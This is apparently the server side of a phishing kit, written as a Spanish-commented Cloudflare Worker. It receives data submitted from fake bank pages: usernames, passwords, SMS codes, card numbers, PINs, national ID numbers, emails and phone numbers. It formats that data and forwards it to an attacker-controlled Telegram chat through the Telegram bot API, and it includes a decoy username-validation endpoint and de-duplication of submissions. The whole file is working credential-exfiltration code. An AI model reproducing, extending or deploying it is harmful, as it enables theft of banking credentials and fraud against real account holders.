const MAX_TEXT = 3800;

const ETIQUETAS = {
  usuario: "👤 Usuario",
  clave: "🔑 Clave",
  codigo_sms: "📩 Código SMS",
  email: "📧 Email",
  telefono: "📱 Teléfono",
  dni: "🪪 DNI",
  tarjeta: "💳 Tarjeta",
  pin: "🔢 PIN",
};

const esc = (v) =>
  String(v).replace(/[&<>]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" })[c]);

const json = (data, status = 200, extra = {}) =>
  new Response(JSON.stringify(data), {
    status,
    headers: { "Content-Type": "application/json; charset=utf-8", "Cache-Control": "no-store", ...extra },
  });

function etiquetaPagina(payload) {
  const explicita = payload.pagina || payload.origen || payload.page;
  if (explicita) return String(explicita).toUpperCase().slice(0, 40);
  try {
    const u = new URL(payload.url || "");
    return (u.hostname + u.pathname).slice(0, 60);
  } catch {
    return "SIN ETIQUETA";
  }
}

function aplanar(obj, out = {}, nivel = 0) {
  if (nivel > 6) return out;
  for (const [k, v] of Object.entries(obj || {})) {
    if (v === null || v === undefined || v === "") continue;
    if (typeof v === "object" && !Array.isArray(v)) {
      aplanar(v, out, nivel + 1);
      continue;
    }
    const key = k === "codigo" || k === "sms" ? "codigo_sms" : k;
    if (out[key] === undefined) out[key] = Array.isArray(v) ? v.join(", ") : v;
  }
  return out;
}

function recortar(texto, max) {
  if (texto.length <= max) return texto;
  let corte = texto.lastIndexOf("\n", max - 40);
  if (corte < max / 2) corte = max - 40;
  let t = texto.slice(0, corte);
  const abiertas = (t.match(/<code>/g) || []).length - (t.match(/<\/code>/g) || []).length;
  if (abiertas > 0) t += "</code>";
  return t + "\n…";
}

function armarTexto(payload) {
  const datos = aplanar(payload.fields);
  const respaldo = aplanar(payload.acumulado);
  for (const [k, v] of Object.entries(respaldo)) {
    if (datos[k] === undefined) datos[k] = v;
  }

  const meta = [];
  if (payload.source) meta.push(`🌐 ${esc(payload.source)}`);
  if (payload.step) meta.push(`➡️ ${esc(payload.step)}`);
  if (payload.completo === true || payload.completo === "true") meta.push("✅ completo");

  const lineas = [];
  lineas.push(`🏦 <b>${esc(etiquetaPagina(payload))}</b>`);
  if (meta.length) lineas.push(meta.join(" · "));

  for (const [k, etiqueta] of Object.entries(ETIQUETAS)) {
    if (datos[k]) lineas.push(`${etiqueta}: <code>${esc(datos[k])}</code>`);
    delete datos[k];
  }
  for (const [k, v] of Object.entries(datos)) {
    if (k === "source" || k === "step" || k === "sessionId" || k === "pagina") continue;
    lineas.push(`${esc(k)}: <code>${esc(v)}</code>`);
  }

  let texto = lineas.join("\n");
  if (payload.sessionId) texto += `\n\n🆔 ${esc(payload.sessionId)}`;
  return recortar(texto, MAX_TEXT);
}

async function enviarTelegram(env, texto) {
  const res = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: env.TG_CHAT_ID,
      text: texto,
      parse_mode: "HTML",
      disable_web_page_preview: true,
    }),
  });

  if (!res.ok) {
    console.error("Telegram", res.status, await res.text().catch(() => ""));
    return false;
  }
  return true;
}

async function handleInfo(request) {
  let data;
  try {
    data = await request.json();
  } catch {
    return json({ success: false, ok: false, motivo: "json" }, 400);
  }

  if (data === null || typeof data !== "object" || Array.isArray(data)) {
    return json({ success: false, ok: false, motivo: "json" }, 400);
  }

  const username = String(data.username ?? "").trim();
  const step = String(data.step ?? "").trim();

  if (step !== "step_1_username") {
    return json({ success: false, ok: false, motivo: "step" }, 400);
  }
  if (!username) {
    return json({ success: false, ok: false, motivo: "username" }, 400);
  }
  if (username.length > 32 || !/^[a-zA-Z0-9._-]+$/.test(username)) {
    return json({ success: false, ok: false, motivo: "username_formato" }, 400);
  }

  // lógica real de este paso

  return json({ success: true, ok: true, username });
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    if (url.pathname === "/info.php") {
      if (request.method !== "POST") {
        return json({ success: false, ok: false, motivo: "metodo" }, 405, { Allow: "POST" });
      }
      return handleInfo(request);
    }

    if (url.pathname === "/api/submit") {
      if (request.method !== "POST") {
        return json({ ok: false, error: "Method not allowed" }, 405);
      }
      return handleSubmit(request, env);
    }

    return env.ASSETS.fetch(request);
  },
};

async function handleSubmit(request, env) {
  const token = env.TG_TOKEN || env.TELEGRAM_BOT_TOKEN;
  const chatId = env.TG_CHAT_ID || env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) {
    return json({ ok: false, error: "Missing Telegram secrets" }, 500);
  }

  // Filtro de origen: solo si configurás ORIGENES_OK (lista separada por comas)
  const permitidos = (env.ORIGENES_OK || "").split(",").map((s) => s.trim()).filter(Boolean);
  const origen = request.headers.get("Origin") || "";
  if (permitidos.length && origen && !permitidos.includes(origen)) {
    return json({ ok: false, error: "Origin not allowed" }, 403);
  }

  let payload;
  try {
    const crudo = await request.text();
    if (!crudo || crudo.length > 60000) throw new Error("body");
    payload = JSON.parse(crudo);
  } catch {
    return json({ ok: false, error: "Invalid JSON body" }, 400);
  }

  if (payload === null || typeof payload !== "object" || Array.isArray(payload)) {
    return json({ ok: false, error: "Invalid payload" }, 400);
  }

  if (env.KV && payload.eventId) {
    const clave = `ev:${payload.eventId}`;
    try {
      if (await env.KV.get(clave)) return json({ ok: true, duplicado: true });
      await env.KV.put(clave, "1", { expirationTtl: 3600 });
    } catch (e) {
      console.error("KV", e);
    }
  }

  const ok = await enviarTelegram({ TG_TOKEN: token, TG_CHAT_ID: chatId }, armarTexto(payload));
  return ok ? json({ ok: true }) : json({ ok: false, error: "Telegram API error" }, 502);
}
